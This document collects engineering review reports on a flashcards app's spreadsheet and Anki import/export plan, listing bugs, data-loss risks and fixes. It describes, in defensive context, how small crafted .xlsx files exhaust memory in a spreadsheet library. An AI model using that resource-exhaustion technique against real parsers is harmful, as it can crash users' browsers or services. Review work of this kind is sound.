# Phase 3 start council

Four read-only reviewers on Phase 3's plan against the code as built in Phases 1 and 2 (`phase-3` at
87858a5, from main's 975a5f7), one per lens, all on the most capable model. Their reports are
committed here before anyone acts on them; local paths are made repo-relative. Decisions on each
finding follow at the end, once each claim is checked.


## Goal fit and scenarios

## Phase 3 start council: goal fit and scenarios

Read-only review of the Phase 3 plan at 87858a5 ("plan:" below is
`docs/superpowers/plans/2026-11-30-flashcards-phase-3.md`), against Phases 1–2 as merged on
`phase-3`, the spec ("spec:"), the kickoff Q&A (D1, setup 1 and design 2: two formats, both in and
out; spreadsheets as a way to make decks; the photo → table → import path) and the Phase 1–3 Q&A
pages. The yardstick is Dan's use: build or fix a deck in Excel or Numbers on the laptop, study it
on the phone; Anki both ways; Chinese, o-chem and data-science decks.

### The four questions, briefly

1. **Outline row and scenarios.** Every part of the Outline row (spec:516) has a task: `.xlsx`
   (Task 1), table ⇄ blocks (Task 2, through Export in Task 8), Anki text (Tasks 4–5), Import's
   "study here" (Tasks 6–7). S28–S32 are the only Phase 3 rows (spec:565-569), and each names a test
   that proves its expected outcome as written. The proofs are narrow, though. Every `.xlsx` the
   tests read was made by `write-excel-file` (4). Only the HSK sample goes through the converters,
   never the o-chem or data-science recipes (10). `make anki-check` proves only a deck whose sides
   are Basic's Front and Back (11). Task 7's listing still holds the Phase 7 save half and can't
   compile (1).
2. **Laptop to phone.** It doesn't fit yet. Studying a file on the laptop strands it there. An
   `.xlsx` committed to a repo is invisible to the phone's Library (2, 3). A file Numbers or Excel
   saved after opening the app's CSV is refused (5). Export renames a repo deck's file, which
   orphans its progress (6). Re-importing an edited repo deck makes a second copy that Review deals
   too (7). Nothing in the Guide shows the spreadsheet path (9).
3. **Reuse.** The plan reuses `downloadBlob`, and moves `textBlob` next to it. Paste and Import each
   keep a deck on the device with their own code, and two slug functions (8). Import ignores the
   Library's rule that a `.reviews.tsv` is never a deck (12). The "mine" answer and the progress
   export need deck files to keep their own names (6), and the page never points to progress (14).
4. **Dan's choices.** One item is Dan's: whether a repo's `.xlsx` is a deck the Library reads (3).
   The plan still assumes GitHub writes, in Task 7 and the plan's header (1). Dan already settled
   that (phase 2 Q&A items 3 and 6), so cutting it is not a question for him. Every other choice
   below is the agent's to make.

### Findings

| # | Where | Finding and why it matters | Severity | Fix |
|---|---|---|---|---|
| 1 | plan:5, 7, 64, 68, 85, 100-103, 2750, 2779-2797, 3023-3073, 3086, 3309, 3361-3405, 3455-3457; `src/github/index.ts` | **The plan still commits to GitHub before Phase 7.** Task 7's listing imports `commitFiles`, `ConflictError`, `FileChange`, `canWrite` and `signedIn`. Its e2e uses `fakeToken`/`signInAs` and a three-argument `fakeGitHub`. `src/github` exports none of these, and `e2e/fake-github.ts` takes two arguments, so Task 7 fails `tsc` as written. On screen, "Save to a repo" would answer "Sign in first", and the app has no sign-in to offer. The Goal, Architecture, Global Constraints (e2e sign-in, the import commit message), Review Focus 4 and Task 7's tier reason all still describe the save. | Important (blocks Task 7; not Dan's: his phase 2 Q&A item 3 decided it) | In the phase-start commit, cut `saveToRepo`, `importChanges`, `deckFilePath`, `SaveTarget`/`SaveOptions`/`SaveOutcome`/`SaveError`, `IMPORT_CHUNK`/`IMPORT_PAUSE_MS`, their 8 unit tests, the 3 save e2e tests, the save form and the button. Do the same in Goal, Architecture, plan:64, 68, 85 and Review Focus 4. Name each moved item in Phase 7 Task 11's outline, and strike `saveToRepo` from Phase 4's and Phase 5's Consumes. |
| 2 | plan:3451-3458, 3600 (the Guide sentence) | **Without the save, Import offers no route to the repo, which is the only route to the phone.** "Study on this device" keeps a deck on the laptop. The Guide says "commit it to your deck repo yourself", but the file in hand is often an `.xlsx`, which the Library doesn't read (3). Dan would have to Study it, find it under Export, pick Table and download it: three screens for the main loop. | Important | In the save's place, Import offers "Download for your repo" with a format select, Table (.txt) by default. It reuses Task 8's `EXPORT_OPTIONS` build and `downloadBlob`, so no new writer is needed. The Guide sentence names it. Add an e2e test: an `.xlsx` in, a `.txt` out that `parseDeck` reads as the same deck. |
| 3 | `src/ui/library/refresh.ts:51-53, 114`; spec:219-221 | **An `.xlsx` committed to a deck repo is silently invisible on the phone.** `isDeckCandidate` filters by extension before anything reaches the skipped list, so the Library doesn't even list the file as skipped. D1 brought `.xlsx` into scope as a deck format, and the spec says "every file that parses as a deck is a deck". Keeping the master `.xlsx` in the repo is the natural spreadsheet workflow. | Important; **Dan's call** (it widens what the Library reads) | Ask Dan, as a scenario: the deck repo holds `hsk1/ch3.xlsx`; on the phone, Refresh. **A** (Recommended): the Library lists it as skipped: "an Excel workbook: open it in Import / Export, or commit its Table (.txt) export". This is cheap and changes no decision. **B:** the Library reads `.xlsx` decks from repos, with `readBytes`, the 2 MB cap and the lazy chunk. **C:** leave it as is. Until he answers, build A, which is the agent's call. |
| 4 | plan:608-609, 3016-3021, 3860-3872, 4234-4257 | **No workbook from Excel or Numbers is ever read.** Every `.xlsx` the tests read comes from `write-excel-file`, which is circular for S28. A saved workbook has shared strings with rich-text runs, dates as serial numbers with a date style, formula cells with cached values, and Numbers' sheet naming. None of these is exercised. | Important | Add one test whose workbook is built from XML text copied from an Excel-saved file and a Numbers-exported file, zipped in the test with fflate. The fixture stays text for the leak check, since a binary `.xlsx` would be a file it can't scan. Add to *Waiting on Dan*'s phone and laptop checks: export `.xlsx`, then edit and save in Excel and in Numbers and import it back; on the phone, import an `.xlsx` from Files or Drive. |
| 5 | plan:811-816 (`readXlsx`), 782-798 (`sheetRows`) | **The app's CSV, opened in Numbers or Excel and saved as `.xlsx`, is refused with a misleading message.** The app's CSV starts with `#separator`, `#deck`, `#key` and `#columns` lines, and a spreadsheet lays them out as rows above the cards. Numbers can only export (to `.xlsx` or CSV), so this path is likely. `sheetRows` reads row 1 (`#separator:Comma`) as the side names and then refuses: "column B has values but no side name". Phase 1's table reader takes these lines in a CSV (council Y1), but the `.xlsx` path doesn't. | Important | When column A's first non-empty row starts with `#name:`, `readXlsx` reads the leading `#` rows as header lines, joining each row's cells with the `#separator` value (comma by default). This undoes the split on commas inside `#columns`/`#directions`/`#key`. The rows then go through `deckFromRows`, which skips a settings sheet. Add a test: `writeCsv(sampleDeck())` laid into sheet cells as Excel splits it, then read as the same deck. |
| 6 | plan:3917-3925 (`exportNames`), 2588, 3154 | **Export renames the deck's file, which orphans its history.** A repo deck `hsk1/ch3.txt` named "HSK 1 · chapter 3" exports as `hsk-1-chapter-3.xlsx`, and is imported back as `local:hsk-1-chapter-3.txt`. Committed by hand under that name, it is a new deck id. Its progress and, for a repo ticked "This repo's progress is mine", its `ch3.reviews.tsv` no longer pair, and `OrphanedProgress` lists them. | Important | `exportNames` uses the stem of the deck's own `path` (`ch3`), and `fileBase(deck name)` only when there is no path. Import's single-deck `suggestedPath` uses the file's own stem, `fileBase` of `ch3.xlsx` without its extension, so export → edit → import → export keeps `ch3`. Multi-deck Anki text still names each deck by its deck name. Test with a repo deck in `exportFormats.test.ts`. |
| 7 | plan:3170-3179 (`studyHere`); phase 2 Q&A item 4 | **Re-importing an edited repo deck makes a second copy that Review deals too.** An edited copy of a repo deck, studied "on this device", becomes a separate `local:` deck. Dan's item 4 has Review deal every deck, so the same cards come up twice as new, with progress split between the copies. R21's check compares only `local:` paths. | Important | When an imported deck's name matches a repo deck already on the device, the preview says so: "Studying it here makes a second copy with its own progress; to update the repo's deck, download it for your repo (2) and commit it as `<path>`". Test it in `importActions.test.ts`. |
| 8 | `src/ui/library/LibraryPage.tsx:80-85, 101-108, 204-216`; plan:1973-1980, 3153-3194 | **Two codes keep a deck on this device.** Paste builds its own `LoadedDeck` and names it with its own `slug`. Import builds one with `localDeck`, named by Task 5's `fileBase`, which is the same function plus NFC normalisation. A macOS file name in NFD therefore gets two different ids for one deck name, and the paste and the import never meet as "Already on this device". The two also differ in policy: Paste never replaces (S66), while Import asks before it replaces (R21). | Important | One `keepOnDevice(deck, fileName, flagged)` builds the `LoadedDeck`, checks `isLocalName` and stores it, and both Paste and `studyHere` call it. Paste uses `fileBase`, and `slug` goes. Record in the spec's Library bullet why the two differ: Paste is new text and is numbered; Import is a file you edit again, so it asks before it replaces. |
| 9 | plan:3600 (the only Guide change); spec:477-481 | **Dan's first goal has no Guide recipe.** The Guide gains one sentence. Nothing tells Dan how to lay out a sheet and its `settings` sheet (with `key` `Hanzi,Pinyin`, which S64 needs for homographs), when to use `.xlsx` and when CSV UTF-8, or how to get a deck from the laptop to the phone. The photo prompt also answers with `#separator:Pipe` text, which pastes into Excel or Numbers as a single column, so a photo's table can't be checked in a spreadsheet before import. | Important | Task 7 adds a short Guide section, "Make a deck in a spreadsheet". It should say: export a recipe deck as `.xlsx` and use it as a template; the cards on the first sheet, the settings on a `settings` sheet; Import it on this device, or on the phone from Files or Drive; for every device, download Table (.txt) and commit it to the repo (until Phase 7). It also says the photo prompt can be asked for tabs, which paste into cells. Add a `GuidePage.test.tsx` line. |
| 10 | plan:978-994 (S30), 1141-1152, 3757-3765 | **Only the HSK sample is converted.** The o-chem recipe has SMILES with `>>`, multi-line numbered steps and `$` maths. The data-science recipes have fenced code with blank lines, `|>` and quotes, and four directions. These are Dan's own deck kinds, and no format round-trips them in Phase 3 (Phase 1's `roundtrip.test.ts` doesn't either). | Important | One `node` test: for each `decks/**` recipe and each `EXPORT_OPTIONS` entry from table through xlsx, `build`, then `readImport`, then the same `content`. Anki text uses `'keep'`. Any refusal found is drift for Task 8. |
| 11 | plan:1702-1715, 2317-2343, 3989 | **Anki text into Anki is proven only for a Front/Back deck.** `CHECK_DECK`'s sides match Basic by name. The HSK deck has English, Hanzi, Pinyin, Example and Tags. Imported into Basic, Anki keeps only as many sides as that note type has fields, and the hint doesn't say so. A `smiles:` side reaches Anki as raw text, since Anki can't draw it. S31's "Anki imports the export" is unproven for Dan's real decks. | Minor | `anki_check.py` also imports the HSK sample into a note type it creates with the deck's sides, and asserts every field is filled. The hint names the sides and says to make a matching note type first, or to use `.apkg` (Phase 4). The export warns when a deck has `smiles:` values. |
| 12 | plan:2503, 2595-2614 (`readImport`); `docs/deck-format.md:363-366`; `refresh.ts:60-65` | **Import reads a review log as a deck.** The format says "a file whose name ends `.reviews.tsv` is a log: the app never reads it as a deck", but `.tsv` goes straight to `parseDeck`. A log's first event names five "sides", so Import offers a junk deck keyed on times, and Dan's item 4 then deals it in Review. Settings' progress file (`#deck` lines) is also offered. Moving files between laptop and phone makes picking the wrong `.tsv` likely. | Important | `readImport` refuses `*.reviews.tsv`, a log under another name (reuse refresh.ts's `renamedLogReason`, exported) and a file whose first line starts `#deck\t`. Each refusal says where the file goes instead: the deck's Import in the Library, or Settings › Import progress. Two tests in `import.test.ts`. |
| 13 | AGENTS.md:25-27; phase 2 Q&A R33; plan:66, 529, 1333, 2713 | **The tiers predate R33.** AGENTS.md's Tier 1 now names "any change that stores, merges or deletes a learner's data on the device, and any new runtime dependency". Task 1 adds `read-excel-file` and `write-excel-file`. Task 4 adds `turndown`. Task 7's `studyHere` stores decks and media and replaces a deck on Replace. The plan's quote (plan:66) and the three tasks still say Tier 2. | Important | Requote AGENTS.md at plan:66. Set Tasks 1, 4 and 7 to Tier 1 with the security checklist. Task 7's tier sentence (plan:2750) goes with finding 1. |
| 14 | plan:4045-4046, 3829, 3478 | **Several decks at once is unproven, and the page never mentions progress.** Export downloads one file per deck in a loop. Chrome asks before multiple downloads, and iOS Safari may keep only the first (unverified), yet every e2e ticks one deck. Dan's 25 chapter decks are the "several" the spec names. "Study it" opens only the first of a multi-deck Anki import. The page called "Import / Export" never points to Settings' Export progress, which moves progress to the phone. | Minor | Add an e2e test with two decks. If a phone drops downloads, bundle several decks into one `.zip` with fflate. That adds a direct dependency, so it goes through `make add` at Tier 1. "Study it" links to `#/study` with every imported deck ticked. Add one line: "Progress moves with Settings › Export progress." |
| 15 | plan:2595-2614, 3184-3190 | **Relative media in an imported spreadsheet or table file goes missing silently.** A `[sound:ni3hao3.mp3]` or `media/x.png` named in a device-only deck has no file behind it. Only Anki text warns (plan:2149, 2250). | Minor | `single()` in `import.ts` counts relative refs with `mediaRefs` (the `src/format` barrel) and adds the Anki-text warning's wording: the files aren't on this device; they show once the deck sits beside them in a repo; `tts:` needs no file. |


## Reliability

## Phase 3 start council: reliability

Reviewer: reliability lens. Read-only on the repo. Plan `docs/superpowers/plans/2026-11-30-flashcards-phase-3.md` at `phase-3` 87858a5, against the code as merged, the spec, `docs/architecture.md` and the Phase 2 retro.

**How it was checked.** The plan's `src/convert` listings (Tasks 1 to 6) and Task 7's `studyHere` were copied into a scratch clone with its own `node_modules`, holding the pinned `read-excel-file` 9.3.17, `write-excel-file` 4.1.1 (one `fflate` 0.8.3) and `turndown` 7.2.5. Then probes ran against them. The plan's 49 convert tests pass under `TZ=UTC`, `America/New_York`, `Asia/Shanghai` and `Pacific/Kiritimati`. Both libraries treat Excel dates as UTC, so the time zone risk is covered.

**What holds:**
- `local:` ids come from `localDeckId`, and `studyHere` checks every path with `isLocalName` before it keeps anything.
- Refresh and Remove touch only `inRepo` ids, so device-only decks stay out of their reach.
- No listing writes `logs` or a cached log's `stale` reason.
- `textBlob` sits beside the one `downloadBlob`.
- `.xlsx` cells read back as text: `007`, `1/2`, `3-4`, `TRUE` and `=1+1` all survived.
- CSV with a UTF-16 byte-order mark is refused with the "CSV UTF-8" sentence, and so is GBK.

**Counts:** Critical 0, Important 12, Minor 3.

| # | Severity | Finding |
|---|---|---|
| 1 | Important | Import has no size bound, which breaks the spec's memory bound |
| 2 | Important | A small hostile `.xlsx` takes hundreds of MB, or crashes the tab |
| 3 | Important | Real large files fail: `Math.max(...spread)` throws past about 125,000 rows |
| 4 | Important | `studyHere` silently overwrites one deck with another from the same file |
| 5 | Important | A storage refusal part-way leaves half an import, with no message |
| 6 | Important | Replace on this device can detach progress, or attach it to the wrong card, unseen |
| 7 | Important | Anki text doesn't round-trip, and two writer paths skip the read-back rule |
| 8 | Important | A deck from a plain spreadsheet loses its name on export and re-import |
| 9 | Important | Exporting several decks saves only the first on a phone |
| 10 | Important | Other sheets, and formula or error cells, are dropped with no warning |
| 11 | Important | Tasks 1, 4 and 7 are Tier 1 by AGENTS.md's extended line |
| 12 | Important | Task 7's save half doesn't compile against Phase 2's code |
| 13 | Minor | Task 9's test can pass with no worker started, and fails only by a 120 s timeout |
| 14 | Minor | `.xlsx` cells use the General format, so an edit in Excel re-parses them |
| 15 | Minor | BOM-less UTF-16 imports as text full of U+0000 characters |

***

### 1. Import has no size bound, which breaks the spec's memory bound

**Severity:** Important · **Decision:** fix now (Tasks 3, 6, 7)

**Where:**
- the plan, `src/convert/spreadsheet.ts`, line 1254: `await file.arrayBuffer()`, with no size check first;
- the plan, `src/convert/import.ts`, line 2603: the same for `.txt` and `.md`;
- the plan, `studyHere`, lines 3170 to 3194: it keeps a deck of any size;
- `src/ui/library/refresh.ts:42` (`MAX_DECK_BYTES = 2_000_000`);
- the spec, lines 226 to 232.

**What fails:** the spec says the 2 MB per deck file and the 10 MB per refresh are "the bound on memory, since the app loads every deck at each start". Import bypasses both bounds:
- a 150,000-row CSV imported "ok" (151 ms to parse), and `studyHere` would keep it;
- from then on, every start loads every card (`AppData`'s `listDecks`), and Review deals every deck (Dan's Phase 2 item 4).

This is Phase 2's speed-at-scale finding again, through a new door. Phase 4's `.apkg` reuses `studyHere` and adds media with no bound. Local media is never pruned either: Replace and Remove leave the old files behind.

**Fix:**
1. `readImport` refuses a file over a stated cap before `arrayBuffer()`, with a sentence that names the cap.
2. `studyHere` refuses, keeping nothing, a deck whose table text (`writeDeck`) is over `MAX_DECK_BYTES`, the same rule a repo deck meets.
3. Name both caps in the spec's *Deck repos* paragraph, and in `docs/deck-format.md`.
4. Add a test that counts the result, not time: a 3 MB CSV is refused, and a 1.9 MB one is kept.

### 2. A small hostile `.xlsx` takes hundreds of MB, or crashes the tab

**Severity:** Important · **Decision:** fix now (Task 1; Task 9 makes it worse by letting `blob:` workers start)

**Where:**
- the plan, `readXlsx`, line 806, which hands the whole file to `readXlsxFile`;
- `read-excel-file` 9.3.17, `modules/zip/unzipFromArrayBuffer.js:54-59`: `unzipAsync(archive)` drops the `.xml`-only filter its caller passes at line 33;
- `read-excel-file` 9.3.17, `modules/xlsx/parseSpreadsheetContents.js:45`, which decodes every entry to a string;
- `read-excel-file` 9.3.17, `modules/xlsx/parseSheet.js:63`, which pads every row out to the rightmost column that holds a value.

**What fails, measured in the scratch clone:**
- **The filter isn't applied.** A 391 KB file with a 400 MB `xl/media/image1.png` raised peak memory by 575 MB, and still imported "ok". A 587 KB file with a 600 MB entry, `.png` or `.xml`, stopped only at V8's 512 MB string cap: "Cannot create a string longer than 0x1fffffe8 characters".
- **Rows are padded.** One stray cell in column XFD turned a 26 KB file of 2,000 rows into 808 MB and 4.3 s, and a 7.9 KB file of 500 rows into 269 MB. Add one cell at row 1,048,576 (alone, that's a 1.5 KB file giving 1,048,576 rows in 213 ms), and the padding is billions of cells: certain to crash.

A phone's tab dies far sooner. Nothing is stored, because the preview comes first, so no data is lost.

**Fix:** before `readXlsxFile`, scan the file with `fflate`:
1. Read the declared sizes with `unzipSync(bytes, { filter: (f) => { total += f.originalSize; return false; } })`. Nothing is inflated. `fflate` allocates each entry at its declared size (`out: new u8(su)`, `browser.js:2622`, `:2686`), so the scan bounds memory.
2. Refuse a workbook whose declared total is over a cap, say 20 MB.
3. Inflate only the first sheet's XML, and scan its `r="…"` references for the last row and column. Refuse when rows × columns is over a cap, say 2 million cells.
4. Pass `sheets` so only the cards sheet and `settings` are parsed.
5. Test both crafted files: each is refused with a sentence.

### 3. Real large files fail: `Math.max(...spread)` throws past about 125,000 rows

**Severity:** Important · **Decision:** fix now (Tasks 1, 5)

**Where:**
- the plan, `sheetRows`, line 790: `for (let col = 0; col < Math.max(...kept.map(...)); …)`;
- the plan, `readAnkiText`, line 2169: `Math.max(labels?.length ?? 0, ...notes.map(...))`.

**What fails:**
- 150,000 Anki notes: `RangeError: Maximum call stack size exceeded` (`anki-text.ts:140` in the scratch copy).
- An `.xlsx` of 150,000 rows: the same error (`xlsx.ts:61`).

Node's limit is between 120,000 and 150,000 arguments, and Chrome's main thread is similar. A heavy Anki user's "All Decks" export reaches this. Import then shows "couldn't be read: Maximum call stack size exceeded".

`sheetRows` also recomputes the spread on every pass of the loop, so its work grows as columns × rows.

**Fix:**
- Compute each width once, with a loop: `let width = 0; for (const k of kept) width = Math.max(width, k.cells.length);`.
- Add a unit test at 200,000 rows through `readImport`, for both readers, that checks the result. It times nothing. This is the retro's "measure at scale from the first task that reads it".

### 4. `studyHere` silently overwrites one deck with another from the same file

**Severity:** Important · **Decision:** fix now (Task 7)

**Where:**
- the plan, `studyHere`, lines 3175 to 3192;
- compare `importChanges`, line 3225, which refuses this case for the save.

**What fails:** two Anki decks, "Verbs (irregular)" and "Verbs irregular", both get `suggestedPath` `verbs-irregular.txt`.
- Probe: `studyHere` returned `studied` with both names, so the page says "On this device now: Verbs (irregular), Verbs irregular".
- The store held one deck: `local:verbs-irregular.txt`, holding "Verbs irregular".

Any two names that `fileBase` folds together do this, for example ones that differ only in punctuation or case, or emoji-only names, which all become `deck.txt`. Phase 4's `.apkg` sub-decks make it likelier.

**Fix:** before the "exists" check, number the paths that repeat within one import (`-2`, `-3`, the paste's `numbered` rule), or refuse with `importChanges`' sentence. Add one test.

### 5. A storage refusal part-way leaves half an import, with no message

**Severity:** Important · **Decision:** fix now (Task 7)

**Where:**
- the plan, `studyHere`, lines 3181 to 3192: each `putMedia` and `putDeck` is its own transaction;
- the plan, `ImportPanel.study`, lines 3354 to 3359: no `try`, called as `void study(false)`.

**What fails:** in the probe, `QuotaExceededError` on the second `put` made `studyHere` throw:
- deck A was kept, and deck B wasn't;
- the panel catches nothing: no message, and no `reloadDecks`;
- with Replace, the import is left half replaced.

Phase 2 says a refusal in words everywhere (`reasonOf`).

**Fix:**
- A store function that puts every deck, and its media, in one `readwrite` transaction.
- In the panel, `catch` the error and show "Nothing was kept on this device: <reasonOf>", then call `reloadDecks` in `finally`.
- Add a test with a refused `put`.

### 6. Replace on this device can detach progress, or attach it to the wrong card, unseen

**Severity:** Important · **Decision:** fix now (Task 7); Dan if it changes the outcome of S32

**Where:**
- the plan, line 3461: "Replacing keeps the progress made on this device for cards with the same key.";
- the plan, `studyHere(replace)`, line 3176;
- `src/progress/replay.ts:292` (`keysWithHistory`);
- Phase 2 Q&A R11.

**What fails:** nothing compares the old deck with the new one. Three ways progress goes wrong:
- **A different key setting.** An `.xlsx` without a `settings` sheet is keyed on its first side, while the deck on the device was keyed on Hanzi. All of its history detaches.
- **Key values that change.** The Anki round trip of finding 7 changes keys, and those cards' history detaches.
- **A new card on an old key.** A new file reuses a key for a different card, so the card takes another card's grades. R11 refuses exactly this in Phase 5's editor.

In every case the events stay in `unsaved`, but nothing says which cards lost their history.

**Fix:** with the "exists" answer, compute `keysWithHistory(await listUnsaved(id))` against the new deck's `cardKey`s. Show:
- how many cards with progress here aren't in the new file;
- any change to the key setting;
- any new card whose key has history.

Phrase it as R11 does. Add a test.

### 7. Anki text doesn't round-trip, and two writer paths skip the read-back rule

**Severity:** Important · **Decision:** fix now (Tasks 4, 5)

**Where:**
- the plan, *Global Constraints*, line 72: "every writer path checks that its text reads back as the same deck (R6, Y2)";
- the plan, `writeAnkiText`, line 2270, and `writeXlsx`, line 843: neither runs a check;
- the plan, `htmlToMarkdown`, lines 1490 to 1506;
- the plan, the test at lines 1898 to 1908, which round-trips `CHECK_DECK` only.

**What fails:** in the probe, `sampleDeck` went through `writeAnkiText('keep')` and back through `readAnkiText`:
- card 1's Example gained `"  "` before its line break;
- card 3's `=SUM(A1:A3) @dataclass` became `\=SUM(A1:A3) @dataclass`.

Ordinary values change too:

| Value | Read back as |
|---|---|
| `a_b_c` | `a\_b\_c` |
| `C:\Users\dan` | doubled backslashes |
| `x * y` | `x \* y` |
| `List<String>` | `List\<String>` |
| `1. step` | `1.  step` |
| `- item` | `-   item` |
| `[x]` | `\[x\]` |
| a bare URL | a Markdown link |

A changed key detaches progress on Replace (finding 6).

**Fix:**
- Make turndown's `br` rule write `\n`: the app's renderer has `breaks: true` (`src/render/markdown.ts:131`).
- Escape only what changes rendering: drop a backslash when `markdownToHtml` gives the same HTML without it.
- `writeAnkiText` notes each value that won't come back as written (`htmlToMarkdown(markdownToHtml(v)) !== v`), key sides first, as Export notes.
- Run the round-trip test on `sampleDeck`.
- Say in the plan that `.xlsx` skips a read-back check (it is asynchronous), and why, or add one to `writeXlsx`.

### 8. A deck from a plain spreadsheet loses its name on export and re-import

**Severity:** Important · **Decision:** fix now (Tasks 3, 8)

**Where:**
- the plan, `writeCsv`, line 1224: `headerLines: deck.table?.headerLines ?? true`;
- `src/format/table.ts:332-338`: `#deck` is written only when headers are needed;
- the plan, `exportNames`, line 3917;
- `src/format/deck.ts:70`: `readsBack` reads under `${deck}.txt`.

**What fails:** in the probe, `Vocab List.csv` imported as the deck "Vocab List", with `headerLines: false`.
- Its CSV export, `vocab-list.csv`, holds no `#deck`, and imports again as "vocab-list".
- Its Table export, `vocab-list.txt`, does the same.

`readsBack` can't see it, because it reads back under the deck's own name, not the file's. S29 says "the same deck", but its tests use a deck with header lines.

**Fix:**
- Export writes header lines whenever `nameFromFile(exportName) !== settings.deck`, or always.
- `readsBack` takes the real file name.
- Add a plain-spreadsheet case to Task 8's round trips.

### 9. Exporting several decks saves only the first on a phone

**Severity:** Important · **Decision:** fix now, or Dan (Task 8). Can't be verified here: it needs a phone.

**Where:**
- the plan, `ExportPanel.run`, line 4046: `for (const file of files) downloadBlob(file.name, file.blob)` runs in one click;
- the plan, *Global Constraints*, line 69: "any deck, or several".

**What fails:**
- Chrome asks to allow "download multiple files", and holds the rest until it's allowed.
- iOS Safari is known to act only on the first download a tap starts, and its 40 s prompt is why `downloadBlob` waits.

The page then says nothing about the files that never saved. The e2e test exports one deck.

**Fix:**
- Several decks become one `.zip` (`fflate`'s `zipSync`, already bundled by Task 1), or the page lists a Download button per file.
- Add an e2e test that ticks two decks.
- Add it to Dan's S13 phone check.

### 10. Other sheets, and formula or error cells, are dropped with no warning

**Severity:** Important · **Decision:** fix now (Task 1)

**Where:**
- the plan, `readXlsx`, lines 811 to 813;
- the plan, `cellText`, lines 754 to 762.

**What fails:**
- **Other sheets.** A teacher's workbook with sheets "Chapter 1", "Chapter 2" and "Chapter 3" imports only Chapter 1, and says nothing about the rest. A hidden first sheet is taken as the cards.
- **Formula cells.** Probe: a formula with no cached value (a file written by a script) reads as `""`, and so do `#N/A` and `#DIV/0!`. Nothing warns. If that cell is on the key side, it becomes a flagged empty key.

**Fix:**
- Warn with the names of the sheets left out: "a workbook holds one deck, on its first sheet".
- Count the empty cells whose XML held `<f>` or `t="e"` (the step 3 scan in finding 2 sees them), and warn with that count.

### 11. Tasks 1, 4 and 7 are Tier 1 by AGENTS.md's extended line

**Severity:** Important · **Decision:** fix now (the plan's tier lines)

**Where:**
- `AGENTS.md:25-27`: Tier 1 covers "any change that stores, merges or deletes a learner's data on the device, and any new runtime dependency";
- the retro, *Retuning*, R33: "Phase 3's start council applies the extended line";
- the plan, lines 529, 1333 and 2713, which say Tier 2.

**What fails:** each task meets the line:
- Task 1 adds `read-excel-file` and `write-excel-file`;
- Task 4 adds `turndown`;
- Task 7 keeps and replaces device decks, where findings 4 to 6 sit.

Each would get the lighter review, with no security checklist.

**Fix:** make all three Tier 1, with the checklist. For Task 7, add a data-safety line: what Replace keeps, its atomicity, and its bounds.

### 12. Task 7's save half doesn't compile against Phase 2's code

**Severity:** Important · **Decision:** fix now (the start council's cut)

**Where:**
- the plan, line 3086: it imports `commitFiles`, `ConflictError` and `FileChange`;
- the plan, line 3309: it imports `canWrite` and `signedIn`;
- the plan, line 2990: it imports `signInAs`, and calls `fakeGitHub` with three arguments;
- the plan, line 64: *Global Constraints* names `signInAs`;
- `src/github/index.ts` at 87858a5 exports none of the five;
- `e2e/fake-github.ts:16` takes `(page, repos)` only.

**What fails:**
- `make lint` and `make check` fail on the listing as written.
- The signed-out e2e test expects a "Sign in first" message from a page that will have no sign-in until Phase 7.

**Fix:** move all of this to Phase 7's Task 11 now:
- `saveToRepo`, `importChanges`, `SaveOutcome`, `SaveTarget`, `IMPORT_CHUNK` and `IMPORT_PAUSE_MS`;
- the save form;
- the three save e2e tests;
- the `vi.mock('../../github')`;
- the Global Constraints line.

Keep `importChanges`' duplicate-path refusal, as `studyHere`'s (finding 4). Correct Task 11's Phase 4 consumer list, line 4407, to match.

### 13. Task 9's test can pass with no worker started, and fails only by a 120 s timeout

**Severity:** Minor · **Decision:** fix now (Task 9)

**Where:** the plan, `e2e/large-spreadsheet.spec.ts`, lines 4234 to 4257.

**What fails:**
- If a later `fflate` or library version stops using Workers at these sizes, the test still passes. It proves nothing, and Task 1's note relies on it to catch exactly that.
- On a regression, it waits the full 120 s for a download, then reports a timeout rather than the CSP violation.

**Fix:**
- Count the work: record `page.on('worker')`, and expect at least one worker during the export and one during the import.
- Race the download against the first `cspViolations` entry, so a blocked worker fails at once and is named.

### 14. `.xlsx` cells use the General format, so an edit in Excel re-parses them

**Severity:** Minor · **Decision:** fix now (Task 1)

**Where:**
- the plan, `writeXlsx`, line 849: `{ value, type: String }`;
- the generated `xl/styles.xml` holds one empty `<xf>` and no `numFmt` 49 (`@`);
- `docs/deck-format.md`'s new sentence, plan lines 887 to 888.

**What fails:** the CSV hint sends learners to `.xlsx` to edit in Excel. There, re-entering a cell turns:
- `1/2` or `3-4` into a date;
- `007` into `7`;
- `=…` into a formula.

So "Excel never reads a value that starts with `=` as a formula" holds only until the cell is edited.

**Fix:** `format: '@'` on every cell, and on each column if `write-excel-file` takes it. Narrow the doc sentence to fit.

### 15. BOM-less UTF-16 imports as text full of U+0000 characters

**Severity:** Minor · **Decision:** the phase-end list (Task 3)

**Where:** the plan, `decodeUtf8`, lines 1241 to 1250.

**What fails:** UTF-16LE with no byte-order mark, ASCII only, decodes "fine" as UTF-8. Probe: it imported with sides `"E\u0000n\u0000g…"`, and would be kept with NULs in its keys.

**Fix:** refuse decoded text holding U+0000, with the same "save as UTF-8" sentence. Add one test.

***

The probe files live in the council's scratch clone, `scratchpad/p3-council-rel/repo/src/convert/probe-*.test.ts` and `src/ui/import-export/probe-study.test.ts`. Nothing was changed in the repo but this file, and nothing is left running.


## Security

## Phase 3 start council: security

Reviewer: security. Read-only, over `phase-3` at 87858a5. I read AGENTS.md (the Tier 1 line, *Reviews*,
*Stops*), the spec's *Constraints*, *Deck files*, *Deck repos, tokens and security* and *The editor,
import and export*, the Phase 2 end council's security part, the Phase 3 plan whole, and the code the
plan consumes (`src/github/ref.ts`, `src/format/settings.ts`, `validate.ts`, `values.ts`,
`src/ui/library/LibraryPage.tsx`, the `Makefile`, `.github/dependabot.yml`).

Probes ran in a scratch clone with its own `node_modules`
(`scratchpad/p3-council-sec/repo`): Task 0's three listings as written, then this plan's real
`make add` runs through it (the two spreadsheet libraries, `turndown`, `@types/turndown`, DOMPurify
3.5.0); Tasks 1 to 6's `src/convert` listings and Task 8's `exportFormats.ts`, type-checked clean;
probe tests (`src/convert/probe-sec.test.ts`, `probe-tts.test.ts`); a browser bundle of
`src/convert` (`probe.vite.config.ts`); headless LibreOffice on the exports (`lo/`); Anki 26.9.4's own
import through `uv` (`anki/`); `npm view`, `npm audit` and `npm pack` against the registry. The main
repo was not touched. Nothing is left running. "Verified" means run here; "by reading" means not run.

### Security checklist (the plan's design)

- **Secrets: fine in the app, one finding on the developer machine.** Phase 3 holds no token and
  names none; the bundled converters make no request. `make anki-check` runs about 14 unpinned
  Python packages in a shell that exports Dan's secrets (F5).
